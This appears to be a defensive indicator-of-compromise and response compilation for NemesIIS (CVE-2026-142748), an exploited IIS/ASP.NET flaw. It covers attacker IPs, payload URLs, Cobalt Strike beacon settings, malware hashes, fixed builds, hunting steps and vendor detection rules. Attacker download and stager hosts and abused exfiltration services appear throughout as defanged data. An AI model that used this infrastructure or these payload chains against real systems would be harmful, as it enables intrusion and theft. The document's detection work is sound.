| 192.236.152[.]52, 188.253.112[.]109, 47.103.211[.]180, 69.48.229[.]121, 69.8.136[.]156, 92.118.204[.]235, 146.0.236[.]50, 43.167.217[.]64, 146.70.14[.]25 | Source addresses of activity seen by Previdian on 9 December; the same list includes 23.95.230[.]28 from section 6.3 | [P] |
| 130.94.109[.]54 | Stager host serving `x.ps1`, saved as `C:\Windows\Temp\b.dat` (seen 10 December) | [BD] |
| 154.66.106[.]155:8080 | Download host for `msedge.exe`, saved as `C:\Windows\Temp\svchost.exe` | [BD] |
| 130.12.182[.]25:8080 | Download host for `winhost.exe` | [BD] |
| 104.223.123[.]137:30004 (`/file.exe`) | Download host for a shellcode loader pulled with curl by the IIS worker process after a connectivity test | [BD] |
| 91.224.92[.]155, 104.248.167[.]239, 64.227.29[.]56 | Added to the Rapid7 IOC list on 11 December next to the exploit source addresses of section 6.3; role not stated individually | [R7] |
| Beacon URIs `/Swagger/Display/ver2/v9.26/cloud/2A8GE` (GET) and `/Swagger/Define/ver2/v4.01/cloud/XLNZ7` (POST) on 38.33.137[.]165:21053; user agent `Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6`; cookie name `8VN_9UCLRGUJLNXY5V9DBPGQ9GRK18AKHEBY`; POST parameter `_SAGVRQVD` | Cobalt Strike HTTP beacon configuration of the mass campaign | [BD], [R7] |
| 167.172.148[.]209:80 (`/7d7f94ffc8.ps1`) | Second-wave payload server; PowerShell under the IIS pool fetched the script, followed by SYSTEM privileges, ransom notes and files renamed to `.tmpab` and `.sorry` | [AW] |
| 130.94.37[.]220 | Payload delivery of a masqueraded `svchost.exe` associated with `/nw2.exe` | [AW] |
| 172.64.80[.]1 | Shared Cloudflare address seen as resolution of the command and control domains; do not block on this association alone | [AW] |
| 132.243.166[.]7 (`/VMware.exe`) | Payload host; PowerShell under the IIS worker saves the file as `v.exe` in the temp folder (seen 10 December) | [BD] |
| 87.118.88[.]159:8000 (`/ssr/Chrome-1.exe`, `/ssr/lake`) | Payload host for the Chrome-1 miner loader, reached with obfuscated `certutil` (seen 11 December) | [BD] |
| neme.excellentboy[.]xyz (`/nemesiis.exe`, `/msedge_http.dll`) | Payload host (seen 11 December) | [BD] |
| exoticamart.oss-ap-southeast-1.aliyuncs[.]com (`/fiz8WmvaGt4RoQie.exe`, `/9AQXNxD9Cn1WMU9.bin`) | Attacker-created Alibaba Cloud OSS bucket serving payloads fetched by `ml.ps1`; do not block the provider domain | [BD] |

### 6.2 Abused legitimate services

These are suitable for hunting in connection with `w3wp.exe` child processes, not for blanket blocking.

| Indicator | Use | Source |
|---|---|---|
| webhook[.]site | Reconnaissance and exfiltration | [AW] |
| ntfy[.]sh | Chunked POST exfiltration | [AW] |
| filebin[.]net/nemesiis2026/ (`*.ps1`), fetched with user agent `curl/8.5.0` | Script hosting | [FE], [BD] |
| trycloudflare[.]com quick tunnels | Ephemeral hosting of loaders and installer scripts; the observed host is listed in section 6.1 | [SYM] |

### 6.3 Exploitation source addresses

Published by Blackpoint Cyber as sources of exploitation attempts [BP]. Many are in hosting provider ranges and will age quickly.

```
23.95.230[.]28      23.154.136[.]177    23.157.88[.]31      38.91.106[.]5
38.99.82[.]151      38.107.226[.]234    38.114.123[.]5      38.143.66[.]60
64.227.158[.]5      67.220.72[.]79      67.220.73[.]34      67.220.85[.]202
134.209.196[.]5     134.209.214[.]41    137.184.195[.]44    138.197.154[.]169
159.65.90[.]60      162.243.114[.]228   169.197.142[.]15    178.62.196[.]82
178.128.46[.]165    180.102.245[.]171   203.55.81[.]2       211.167.32[.]172
211.167.38[.]218    211.167.38[.]226    211.167.49[.]15     211.167.49[.]80
216.36.117[.]81
```

Additional addresses appear in a hunting query aggregated by ThreatDefence [TD], and Rapid7 lists them in its IOC section [R7]. On 11 December Rapid7 corrected 67.220.7[.]79 to 67.220.72[.]79 (already in the first list); ThreatDefence still lists both, so treat 67.220.7[.]79 as likely erroneous. Who first reported the others could not be established for this document:

```
23.166.88[.]28      23.166.88[.]129     23.166.88[.]228     38.75.137[.]171
38.91.106[.]108     38.91.107[.]112     38.114.120[.]119    67.220.7[.]79
68.164.5[.]119      68.168.29[.]21      68.168.29[.]23
```

## 7. Malware and File Hashes (SHA-256)

| Hash | File | Family and context | Source |
|---|---|---|---|
| `f004643fe2538eae4051661e0a567498d46c81c934bf0e0a8ea2ed454e39cc41` | `nw.exe`, dropped as `svchost.exe` | TDGate, Rust-based remote access and tunnelling implant; Symantec lists the same hash as a masqueraded beacon implant | [BP], [FE], [AW], [SYM] |
| `92e0ef107b8f1091b57d552075417d246cb2ece5abef48c85da58d63c4bb7bbd` | Loader script | Variant D downloader | [FE], [H] |
| `848b00a1917641c94c516f7df6f76cd15430067227fdcb8dbefb75645c8f2259` | `cve.exe` | Payload from 45.248.9[.]172 | [FE], [SYM] |
| `958313a5d79f9746dfc993f86b27f14a5b1afde8828c4ce6b1a250317eb2a93e` | `v8agent.exe` / `winsvc.exe` | FleetAgent V8 (Go module `fleetagentv8`) | [BP] |
| `f7ad94dd80c54168eb486024dd143143543c0e930e4d6789d37b49c3d4088579` | `avkiller_2d.zip` | Deployment archive with suspected defence evasion tooling | [BP] |
| `64e12790ce9c2034a88f5ab07bbce5ff7f44a0709e06b908a52df239b0ab8cdb` | `WINMM.dll` | Sideloaded loader | [BP], [FE] |
| `a976f0d51770b827dc18a34203d5553d09c95834183e8a614b648ce5f8963e01` | `config_oegzvp.tmp` | Protected payload read by the loader | [BP], [FE] |
| `9783cdd475c54ec21a035b5035c80329fa14be830c71c7c133de06ed98ad86d8` | `zoom.exe` | Legitimately signed Zoom binary abused for sideloading. Do not block by hash; alert on execution from a temp staging folder | [FE] |
| `1a7e72ba208a6bf250530ff5b7796fda7aa23fb7db9ddcde0f894675b48529c0` | `recovery-stage.ps1` | Script from the 149.56.17[.]168 host | [H] |
| `1e2d3265e4b6eb47f79a5b0aa7c81e809aece78f302b328054dce44be4e11e96` | `Administrator_svc.ps1` | Script from the 149.56.17[.]168 host | [H] |
| `3759c83512fb5e5012177285393a5ddcc3b221ca426373da997d5dd7dc029adb` | Batch script `f` | Installs the netsrv miner and `tesst.json` configuration | [H] |
| `5ca0e85ccae777ee3e0ffcf3588bc7fe03229753f4e9e49331426ef7a28c1257` | Payload on the Alibaba Cloud object storage host | NukeRAT download | [H] |
| `904f2ba6d5a4d7d1987170f87d21b6d8c2cb32dc17bb2a3576e168ea2fd6dbb9` | `EfsRuntime.cs.gz` | Compressed source payload | [H] |
| `90a17fd47fe1042cd86ae32fba8d9a5ccdef6162578d9c384fe534112700fb64` | `Invoke-ConPtyShell.ps1` | Public reverse shell tool; hash of the public file | [H] |
| `99d8cac47b4375cc521d625fdbb3ef80dd735fb0b698c79b5d43dac1fb974820` | ASPX web shell | Older web shell | [H] |
| `9a8e9d587b570d4074f1c8317b163aa8d0c566efd88f294d9d85bc7776352a28` | `godpotato-net4.exe` | GodPotato privilege escalation tool | [H], [SYM] |
| `9b37d451a5ff56a337a5398713326e98b07f70c672e3a1fd642dfc68a016d97b` | `agent-windows-stable` | Rust miner dropper | [H] |
| `a50d9954c0a50e5804065a8165b18571048160200249766bfa2f75d03c8cb6d0` | `svchost.exe` | Malicious masqueraded binary | [H] |
| `7ae476e5512cfc5a1b8e43047ffd4e9d04b0e5d4ba80db5e1c0f3c99f655ebfe` | `FinalNimAgent.exe` | Nim-based agent | [H] |
| `0d3f761873a729132988c52770e8aa379724e582bf37fc917c07e05bed1a7fa3` | `tesst.json` | Miner configuration | [H] |
| `30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2` | `netsrv.exe` | Miner from 134.255.225[.]217 | [H] |
| `29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa` | `netsrv.exe` | Miner from 38.242.137[.]130 | [H] |
| `475c79bf20db3c9e6d3b6c2ccbce8720b304ef02a6a590012e1b5dc475a1b9db` | `p214e94.ps1` | PowerShell loader, NemesIIS-End campaign | [SYM] |
| `6cf67cc4f8db8c5d03f74398a2f07d7f83d281b6efe316a3e25459540cda32f5` | `c2py_watch_4c8e5c05.ps1` | Script of the `c2py` Python implant | [SYM] |
| `ec17d94799abc46b219f2cbcc46652857d2c5fb95b1434992398752385afdd37` | `run_support.ps1` | Script of the `c2py` Python implant | [SYM] |
| `0c1abd84493b0f6b8599c643fdfa448c3f48b50035f2df16e09f4d1f803e39b7` | `svchost.` + 5 random characters in `C:\Windows\System32` | Mallox ransomware sample, 698,880 bytes, run as SYSTEM | [BD] |
| `56813d5b3e613d332cb471b1a777c111a87cb16bfa568a23b639f7bc16b17666` | `nvm.exe` in `C:\Users\Public` | Dropper downloaded as `band.png` from 212.83.162[.]37; 5,475,328 bytes | [BD] |
| `49802358d111c1e28a9919f50cc3e42f146381ec27bf3135c32035866ff3f377` | PowerShell loader | Loader that injects the Cobalt Strike beacon | [TD], [R7] |
| `1d40ff787d0c23b70fd2f2c16c1d863b0579a549ef3a02661d1022db64a6155c` | `b.ps1` (renamed `x.ps1`) | PowerShell stager from 149.104.83[.]63 | [SYM] |
| `eae2c9fb5158fcf58135f32912c6d53cae8ddf8c7022593463630b21a9f82cfe` | Not named | Listed as suspicious file in the `x.ps1` stager activity | [SYM] |
| `23b12f9cd7a3250d26bd329e4e3691028abf51f9061d9e6e9fc2cda1c7f73432` | Not named | Listed as suspicious file in the `x.ps1` stager activity | [SYM] |
| `dffb8d9dabf39a4c7acde03b7874cd697293aaa0526be7363fe3c68e1e72b764` | Not named | Listed as suspicious file in the `x.ps1` stager activity | [SYM] |
| `bfb26c32a47b6ddd438b9073067353a3b7dc8083402e7cb5b2330ff89fde023d` | `file.exe` | Shellcode loader downloaded from 104.223.123[.]137 | [BD] |
| `02c0fd66befa3ef31122fa7dcecf43510c1f067e93e43a0427ef98a72bcdecb0` | `default_jsbg.ashx` | Keyed web shell; hash computed by Field Effect from the Base64 in the write command, file creation not confirmed | [FE] |
| `241e5259ce7f12e1b92d8cd6c60496ddd027bbb089955830415a561a1bb1119f` | `nw2.exe` | Stage 2 TdAgent backdoor delivered from 149.104.111[.]81 | [AW] |
| `358484b3cd2d1c737197a8ece8b174d0c4a981154a95dc81aaead02e50c0a5c3` | `stage1.txt` | Stage 1 PowerShell loader that fetches `nw2.exe` | [AW] |
| `a7ec1c094397b6c44e12d282254efd2c9e887cc3152a6ff22fd26c252db9b98c` | `x_fa37eeab7b.txt` | Stage 1 loader variant with a different campaign token | [AW] |
| `405b5839743f27d94390017b9c049eb370338f44cf4dc170a717a2d7d5aaa306` | `xt.txt` | Minimal test beacon of the same loader family | [AW] |
| `9546cd1caad69b97165ff260f7b779deb39a2834f73bf689e197c4a5b9a2ba85` | `.x19841f-u` | Dropped temporary file | [AW] |
| `802d0178d4577b71094561bf590cb682c0fb4fcb8d5797e6ad4c2ade4f23edb9` | `1.ps1` | PowerShell script with embedded payload, from 45.86.68[.]64 | [AW] |
| `1124fd548bb00538ffc65f1f4c90bbf61adee6f029abb3190b52a507576fb943` | `v.exe` | Executable downloaded as `VMware.exe` from 132.243.166[.]7 by PowerShell under the IIS worker | [BD] |
| `d245e274640e14121fed06ae492cae09832a07cf156deb44690796f75e37ba08` | `Chrome-111.exe` | Chrome-1 miner loader from 87.118.88[.]159:8000 | [BD] |

Further TDGate artefacts: cache file `.dsync_rs.cache`, markers `__TD_DRIVES__`, `@@TDHOST@@`, `@@TDBOOT@@`, protocol identifier `td-enc-v1`, internal hostnames `td-gate.local` and `td-tun.local` [BP].

Observed follow-on activity across sources: machine key and secret theft, cryptomining (XMRig, MoneroOcean), remote access tools (TDGate, NukeRAT, FleetAgent V8, a Nim-based agent), Cobalt Strike, privilege escalation with GodPotato and a print spooler technique, and attempted Mallox ransomware deployment [H], [FE], [BP], [BD]. Sophos states that the ARTEX agentic offensive framework is being used to exploit the flaw and to orchestrate several attack chains [SO]. Field Effect relays Microsoft guidance that reports ARTEX in many NemesIIS attacks, with commands carrying the framework's name and a number [FE].

## 8. Affected and Fixed Versions

Affected: .NET Framework 3.5 and 4.6.2 to 4.8.1 on Windows Server 2016 to 2025 and a range of Windows 10 and 11 releases. Searchlight also identified Windows Server 2012 and 2012 R2 as vulnerable, and ThreatDefence reports lab confirmation that 2012 R2 is exploitable; Microsoft's guidance lists no update for these. Not affected: ASP.NET Core, .NET 5 and later, Azure App Service on Linux [AW], [FE], [TD].

| Framework line | Fixed build |
|---|---|
| .NET Framework 3.5 | 2.0.50727.8990, 2.0.50727.9077 or 2.0.50727.9192, depending on the Windows release |
| .NET Framework 4.6.2 to 4.7.2 | 4.7.4152.0 |
| .NET Framework 4.8 | 4.8.4813.0 |
| .NET Framework 4.8.1 | 4.8.9366.0 |

Source: [AW], based on Microsoft's CVE record. Verify against the live MSRC advisory before relying on these values.
Update packages per Microsoft's 9 December advisory revision: KB5134786 and KB5137295 (Server 2016), KB5137290 and KB5137289 (Server 2019), KB5137287 and KB5137284 (Server 2022), KB5137282 (Server 2025, Windows 11 24H2 and 25H2), KB5137285 and KB5137288 (Windows 10 21H2 and 22H2), KB5137297 and KB5138063 (Windows 11 26H1), KB5137299 (Windows 11 26H2, fixed 4.8.1 build 4.8.10011.0). Check against the live advisory [TS], [TD], [P].
Huntress also notes a separate http.sys flaw, CVE-2026-145705 (iis2bleed), which leaks machine keys and has its own patch [H]. Symantec relays the researchers' list of Windows updates for it: KB5134635 (Server 2025), KB5133464 (Server 2022) and KB5134640 (Server 2019) [SYM].
Bitdefender and ThreatDefence also point to CVE-2026-105519, a separate IIS-related flaw fixed by a 10 December out-of-band Windows update that Microsoft says is exploited; IIS servers need it in addition to the .NET Framework update [BD], [TD]. Qualys lists the out-of-band packages as KB5143580 (hotpatch KB5143588) for Server 2025, KB5143584 for 2022, KB5143582 for 2019 and KB5143581 for 2016, with a CISA KEV due date of 13 December [Q].
For IIS2Bleed, not for NemesIIS, Symantec relays a log pattern from the researchers: 404 responses to 8.3 short names such as `WEB~1.CON`, followed by 206 responses to the same client. Short-name 404s alone prove nothing [SYM].

## 9. Recommended Use

1. **Patch and restart the whole server.** Worker processes keep vulnerable code loaded until restarted. Verify the `System.Web.dll` ProductVersion under `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\` rather than the installed-updates list [BD].
2. **Hunt from 8 December 2026 onward** on every IIS server that was reachable and unpatched. Start with `w3wp.exe` child processes and the request patterns in section 4, then pivot to files, persistence and network indicators.
3. **Treat confirmed execution as compromise.** Preserve logs, generated assemblies and suspicious files before reboot or clean-up [TS].
4. **Rotate secrets** readable by the application pool identity: ASP.NET machine keys, connection strings, service credentials and cloud keys. Patching does not invalidate stolen machine keys, which permit forged ViewState payloads afterwards [AW], [TS]. The separate HTTP.sys flaw CVE-2026-145705 (IIS2Bleed) can also leak machine keys and needs its own patch; take it into account when judging whether keys may have leaked [H], [SYM].
5. **Check the compatibility switches** in section 5.3; enabled values warrant investigation [TS].
6. **Do not rely on IP blocking.** Use the network indicators for retrospective searches in firewall and proxy logs.

### 9.1 Published detection and mitigation rules

Rules, signatures, queries and controls that vendors have published against this vulnerability. This document names them and points to the source in section 10; it does not reproduce rule content. Take the current version from the source.

| Rule or control | Type | What it covers | Source |
|---|---|---|---|
| Microsoft Azure WAF custom rules named `CVE2026142748` for Azure Front Door, Application Gateway and Application Gateway for Containers | WAF | Request filtering for the exploit path; interim control, not a substitute for patching | [BD], [AW], [TD], [R7] |
| GravityZone Live Search queries | EDR hunt | Finding unpatched IIS servers and sites with legacy path handling | [BD] |
| Huntress detection rules linked from the post | Detection rules | Request, compilation and process stages of the exploit chain | [H] |
| KQL hunting queries for Microsoft Sentinel and Defender for Endpoint, plus a read-only PowerShell triage script | SIEM and EDR hunt | Exploit requests, command execution under IIS, traffic to published addresses, machine key reuse after patching and persistence | [TD] |
| WAF protections for the filename-breakout syntax, with pointers to Microsoft and Corelight guidance | WAF and network detection | Interim control while patching is delayed | [TS] |
| Review of the three compatibility switches listed in section 5.3 | Configuration control | Overrides that re-open the flaw if enabled | [TS] |
| Akamai App and API Protector Adaptive Security Engine Rapid Rule 3000993, IIS/ASP.NET Remote Code Execution Attack Detected (CVE-2026-142748) | WAF | Traversal and Unicode quote patterns in URL paths | [AK] |
| Corelight open-source Zeek and Suricata detections | Network detection | Combinations of exploit request features, including variants without the full stock chain; needs cleartext or decrypted HTTP | [AW], [TS], [P] |
| Qualys VMDR QID 92532 (Microsoft .NET Framework Update for December 2026) | Vulnerability check | Missing December .NET Framework update, via Cloud Agent or authenticated scan | [Q] |
| Previdian virtual patches for Cloudflare, AWS WAF and ModSecurity | WAF | Temporary compensating control until the update is installed | [P] |
| Application configuration review: .NET Framework applications explicitly targeting version 4.6.2 or higher | Configuration control | Disables legacy path handling where compatible; interim measure when patching is delayed | [AK] |
| Huntress NemesIIS Windows 4663 Sigma detection pack | Sigma | `w3wp.exe` reading the WinSxS carrier page; needs file auditing set beforehand; validated with a benign canary | [H] |
| Huntress NemesIIS generated-source and assembly YARA rules (three rules) | YARA | Generated VB source with the breakout, public PoC source and compiled App_Web assemblies; still candidates pending validation | [H] |
| ASP.NET machine-key discovery Sigma rules (process creation and registry access), submitted as SigmaHQ PR #6750 | Sigma | Machine key searches and registry queries beneath `w3wp.exe` | [H] |
| Cloudflare WAF rules (name not given in the source) | WAF | Known exploitation patterns; temporary cover only | [H] |
| Qualys TotalAppSec QID 533834 | Vulnerability check | Web application layer detection of the flaw | [Q] |
| Qualys QID 736624 | Vulnerability check | Further Qualys check for the flaw; product not stated, announced for end of day 9 December | [Q] |
| Qualys TruConfirm validation and InstaScan matching | Vulnerability check | TruConfirm tests exploitability with a non-destructive payload; InstaScan matches the advisory against Cloud Agent inventory of IIS hosts with affected .NET Framework versions | [Q] |
| Symantec SONAR behavioural signatures (two; names in the Symantec Protection Bulletin) | EDR | Suspicious file writes linked to web shells after exploitation | [SYM] |
| Symantec Attack Chain Mitigation signatures (12) for SEP and CBX | EDR | `w3wp.exe` launching shells, PowerShell, script hosts, download tools and scheduled task creation | [SYM] |
| Symantec Data Center Security Windows IIS and Web Server hardening policies | Configuration control | Kernel-level process controls that break the exploitation chain | [SYM] |
| Bitdefender Advanced Threat Control (ATC) | EDR | Behaviour-based blocking of post-exploitation activity; does not stop the request | [BD] |
| Setting `System.IO.UseLegacyPathHandling` to false (VulnCheck suggestion) | Configuration control | Disables legacy path handling; test first, older applications may depend on it | [AW], [VC] |
| Sophos Taegis countermeasures, for example IIS Web Server Spawning Command-Line Interface - Possible Malicious Activity 2; Possible Web Shell on IIS Server; Web Shell Executing PowerShell on IIS; IIS Web Server Runs Whoami | EDR and MDR | `w3wp.exe` child processes, web shell activity and reconnaissance commands; further names listed in the source | [SO] |
| Sophos behavioural detections Access_1b, Access_3b, C2_41d, Exec_30a, Prevent_2a and XDR rule PERSIST-WEBSHELL-W3WP-SUSP-CHILD-1 | EDR | Post-exploitation behaviour and suspicious `w3wp.exe` child processes | [SO] |
| Sophos payload detections, for example Troj/FleetAg-A, Troj/NimAgnt-A, Troj/WebShel-VU, Troj/WebShel-VV, ATK/GPotato-A | Endpoint detection | Payloads seen after exploitation; full list in the source | [SO] |
| Rapid7 InsightIDR and MDR detections: Webshell - Discovery and User Enumeration; Webshell - Commands Launched by Webserver; Webshell - IIS Spawns CMD For Reconnaissance | SIEM and MDR | Web shell style command execution under the IIS worker process | [R7] |
| Rapid7 Intelligence Hub Suricata and Sigma detection rules for CVE-2026-142748 | Network detection and Sigma | Rules for Intelligence Hub customers; names not given in the post | [R7] |
| Rapid7 Exposure Command, Vulnerability Management and Nexpose authenticated checks (8 December 2026 content release) | Vulnerability check | Exposure to the flaw on assessed hosts | [R7] |
| Removal of classic ASP.NET from IIS on servers whose applications do not need it | Configuration control | Removes the vulnerable component where unused; interim measure, not a substitute for patching | [Q] |
| Sophos Firewall (XGS, SFOS) IPS signatures 2313414, 67593 (long-path directory traversal), 67594 (cookieless URL rewrite) and 67595 (filename code injection) | IPS | Exploit request stages at the network edge | [SO] |
| Sophos Endpoint IPS signature 2313414 | Endpoint IPS | Exploit attempts against the .NET Framework flaw on the host | [SO] |
| Elastic ES\|QL rule Potential NemesIIS ASP.NET Remote Code Execution Attempt | SIEM detection | IIS access and error log requests combining VB compiler-directive breakout and multi-dot traversal after decoding; indicates an attempt, not execution | [EL] |
| Symantec WebPulse security categories for observed scanner and payload domains and IPs | URL and IP reputation | Blocking of known infrastructure in WebPulse-enabled products | [SYM] |
| Blackpoint detection and automated containment rules (names not given in the source) | MDR | Exploitation, unauthorised command execution and machine key collection | [BP] |
| ThreatLocker Detect community policies TL.NC.1962 (Known IP for NemesIIS Vulnerability) and TL.AAL.1963 (Potential CVE-2026-142748 Exploitation) | Detection rules | Known exploit infrastructure and exploitation attempts; for investigation, not a patch substitute | [TL] |
| ThreatLocker IIS Ringfencing and PowerShell Ringfencing policies with application control | Application control | Blocks web shell execution and secondary payloads started from the IIS worker process | [TL] |
| Elastic endpoint rules Suspicious Microsoft IIS Worker Descendant; Suspicious Microsoft IIS Child Process; Web Shell Detection: Script Process Child of Common Web Processes; Potential IIS Web Shell File Creation; Potential Shellcode Injection via a WebShell | EDR | Generic IIS post-exploitation behaviour; can miss in-process execution without a child process | [EL] |
| VulnCheck Snort 2.9 and Suricata rules sid 12705019 (Request Path Code Injection Attempt) and sid 12705018 (Canonicalization Bypass, Long Path Variant, Attempt) | IDS | Exploit requests with path code injection and the long-path canonicalization bypass | [VC] |
| Acronis file reputation and URL filtering updates, Acronis EDR and MDR behavioural detection (rule names not given in the source) | Endpoint detection and URL filtering | Payload hashes and attacker URLs from the Acronis threat advisory; follow-on activity under the IIS worker; does not fix the root cause | [AC] |
| CrowdSec WAF rule `crowdsecurity/vpatch-CVE-2026-142748`, part of the `crowdsecurity/appsec-virtual-patching` collection and based on Microsoft's Azure WAF rule | WAF | Quote and line-terminator breakout in the request path; interim control, not a substitute for patching | [CS] |

## 10. Sources

| Key | Source | URL |
|---|---|---|
| [H] | Huntress, "Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET" | https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet |
| [AW] | Arctic Wolf, "NemesIIS (CVE-2026-142748), Unauthenticated Remote Code Execution in ASP.NET on .NET Framework, Exploited Within Hours of Disclosure" | https://arcticwolf.com/resources/blog/nemesiis-cve-2026-142748-unauthenticated-remote-code-execution-in-asp-net-on-net-framework-exploited/ |
| [FE] | Field Effect, "Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers" | https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748 |
| [BP] | Blackpoint Cyber, "NemesIIS: Exploitation Attempts and ASP.NET Machine Key Targeting" | https://blackpointcyber.com/blog/nemesiis-exploitation-attempts-and-asp-net-machine-key-target/ |
| [BD] | Bitdefender, "Technical Advisory: NemesIIS Pre-Authentication RCE in IIS and ASP.NET Framework (CVE-2026-142748)" and IOC file | https://www.bitdefender.com/en-us/blog/businessinsights/technical-advisory-nemesiis-rce-in-iis-and-aspnet-framework-cve-2026-142748 and https://github.com/bitdefender/malware-ioc/blob/master/2026_12-nemesiis-iocs.csv |
| [TS] | TrustedSec, "NemesIIS: CVE-2026-142748, Detection, and Response" | https://trustedsec.com/blog/nemesiis-detection-and-response |
| [Q] | Qualys, "NemesIIS (CVE-2026-142748): Find and Fix Exploited ASP.NET Servers Now" | https://blog.qualys.com/vulnerabilities-threat-research/2026/12/09/nemesiis-cve-2026-142748-find-and-fix-exploited-asp-net-servers-now |
| [P] | Previdian, "NemesIIS (CVE-2026-142748): What We Know So Far" | https://blog.previdian.com/nemesiis-cve-2026-142748-what-we-know-so-far/ |
| [TD] | ThreatDefence, "NemesIIS CVE-2026-142748: IIS RCE Patching and Hunting" | https://threatdefence.com/article/nemesiis-cve-2026-142748-iis-aspnet-rce-patching-hunting |
| [SYM] | Symantec, "NemesIIS and IIS2Bleed: Critical Microsoft IIS Flaws Put Web Servers at Risk" | https://www.security.com/threat-intelligence/nemesiis-iis2bleed-iis-vulnerabilities |
| [AK] | Akamai Security Research, "CVE-2026-142748: Unauthenticated RCE (NemesIIS)" | https://www.akamai.com/blog/security-research/cve-2026-142748-unauthenticated-rce-nemesiis |
| [SO] | Sophos, "NemesIIS exploitation targets ASP.NET machine keys" | https://sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys |
| [R7] | Rapid7, "NemesIIS (CVE-2026-142748): Critical Unauthenticated Remote Code Execution in Microsoft .NET Framework" | https://rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework |
| [EL] | Elastic Security Labs, detection rules for NemesIIS and iis2bleed | https://www.elastic.co/security-labs/threat-command/nemesiis-iis2bleed-detection |
| [TL] | ThreatLocker, threat intelligence on NemesIIS and how to protect yourself | https://www.threatlocker.com/blog/threatlocker-threat-intelligence-on-nemesiis-zero-day-proof-of-concept-and-how-to-protect-yourself |
| [VC] | VulnCheck, blog post on CVE-2026-142748 (NemesIIS) with detection rules and workaround | https://www.vulncheck.com/blog/cve-2026-142748-nemesiis |
| [AC] | Acronis, "Critical NemesIIS vulnerability in IIS and ASP.NET: what you need to know" | https://www.acronis.com/en/blog/posts/critical-nemesiis-vulnerability-in-iis-and-aspnet-what-you-need-to-know/ |
| [CS] | CrowdSec Hub, "crowdsecurity/vpatch-CVE-2026-142748" WAF rule | https://app.crowdsec.net/hub/author/crowdsecurity/waf-rules/vpatch-CVE-2026-142748 |

Referenced but not reviewed directly for this document: the Searchlight Cyber write-up (https://www.slcyber.io/research/nemesiis-writeup) and a repository of lab-observed indicators (https://github.com/soufianetahiri/iis2bleed-nemesiis-iocs).

## 11. Limitations

- The Bitdefender IOC file has 49 lines; the hosts and file names in sections 5.2 and 6.1 and the Mallox and `nvm.exe` SHA-256 values in section 7 were taken from it, MD5 values are not listed here. Pull the complete file directly from the repository.
- The ThreatDefence page is now fetched by the automated check and confirms several addresses and a loader hash; the addresses in the second list of section 6.3 were originally taken from a search excerpt of its hunting query and are also listed by Rapid7, but their first reporter is still not established.
- Vendor posts are being updated several times a day. Sources written on 8 and 9 December that state "no indicators" or "not exploited" are superseded.
- Sophos is now fetched directly [SO]; its expanded indicator list on GitHub has not been reviewed for this document.
- The `c2py` implant and the hosts of the NemesIIS-End campaign rest on Symantec alone; no second source confirmed them when they were added.
- Event IDs are given by few sources: Huntress describes Security event 4663 for `w3wp.exe` reading the WinSxS carrier (only with auditing set beforehand) and Sysmon events 1, 11 and 23 for the compilation stage; ThreatDefence uses event 4688 in example queries. Other sources give none.
- Updates after the initial version are produced by an automated task. Hashes, IP addresses and defanged host names that it adds are checked literally against the fetched page of a cited source before publication; file names, commands and context are not machine-verified. Verify indicators against the original sources before acting on them.

## 12. Change Log

Newest entry first. Times in UTC.

| Date and time | Change |
|---|---|
| 2026-12-12 03:25 | Added Acronis timeline entry: corrected first observed activity at 09:22 UTC on 9 December and continued attacker commands on compromised servers on 11 December [AC] |
| 2026-12-12 02:24 | Added Acronis as a source and a rules row for its file reputation and URL filtering coverage, EDR and MDR detection and hardening guidance [AC] |
| 2026-12-12 01:25 | Added Huntress update 7 victim count [H]; Bitdefender file: four payload hosts and domains, two SHA-256 values, file paths, svc32 and system32 backdoor accounts, RDP-3389 rule name and output markers [BD] |
| 2026-12-12 00:25 | Added TdAgent nw2.exe and loader SHA-256 values, two payload hosts, a shared Cloudflare IP, nwt.exe paths, WinNetCacheSvc persistence and ransomware extensions [AW]; confirmed two hosts with [AW] |
| 2026-12-11 23:56 | Added AD discovery commands, sh.aspx and ARTEX note [FE], FleetAgent persistence path [BP], SQL Server stager ports [BD], iis2bleed KBs [SYM]; restored ThreatLocker rules [TL], Elastic endpoint rules [EL]; new source VulnCheck with Snort/Suricata SIDs [VC] |
| 2026-12-11 23:24 | Added Active Directory discovery command line and ~~D~~ to ~~END~~ output section labels from Field Effect update 9 [FE] |
| 2026-12-11 21:24 | Added Sophos Weaxor ransomware telemetry (22 servers, 21 organisations from 9 December) to the timeline [SO] |
| 2026-12-11 18:24 | Added ThreatLocker detect policies TL.NC.1962 and TL.AAL.1963 and ringfencing controls to the rules table; new source [TL] |
| 2026-12-11 18:14 | Added default_jsbg.ashx web shell, hash, headers, decimal-IP download, Notepad++ sideloading and npp tasks [FE]; beacon URIs [BD], [R7]; timeline [TD], [H]; Rapid7 IP correction; CVE-2026-105519 KBs [Q]; Sophos IPS, Elastic, Symantec, Blackpoint rules; new source [EL] |
| 2026-12-11 11:55 | Added timeline entries [AW], [BD], [SO], [P]; three Rapid7-listed addresses, conhost.exe payload and pwd check [R7], [SO], [FE]; Rapid7 and Qualys controls; confirmed rows with [R7], [SO], [SYM]; updated limitations on 6.3 and Sophos |
| 2026-12-11 06:24 | Added Rapid7 Intelligence Hub Suricata and Sigma rules to the rules table and confirmed the Azure WAF rules and the Cobalt Strike stager address with [R7] |
| 2026-12-11 05:24 | Added Sophos [SO] and Rapid7 [R7] as sources: Taegis, Sophos and InsightIDR detections, new output markers and file pattern; confirmed loader hash and Cobalt Strike host with [R7] |
| 2026-12-11 04:24 | Added Qualys TruConfirm exploitability validation and InstaScan inventory matching to the rules table [Q] |
| 2026-12-11 03:01 | Deep review: added Huntress counts, TD scale figures, request, process, file and persistence patterns, CVE-2026-105519 note, Sigma, YARA, Qualys, Symantec, Bitdefender and config rules; corrected WAF rule name and event ID limitation [H], [AW], [FE], [BD], [SYM], [TD], [Q] |
| 2026-12-11 00:25 | Added four stager and download hosts and the file.exe shellcode loader SHA-256 from the Bitdefender IOC file [BD] |
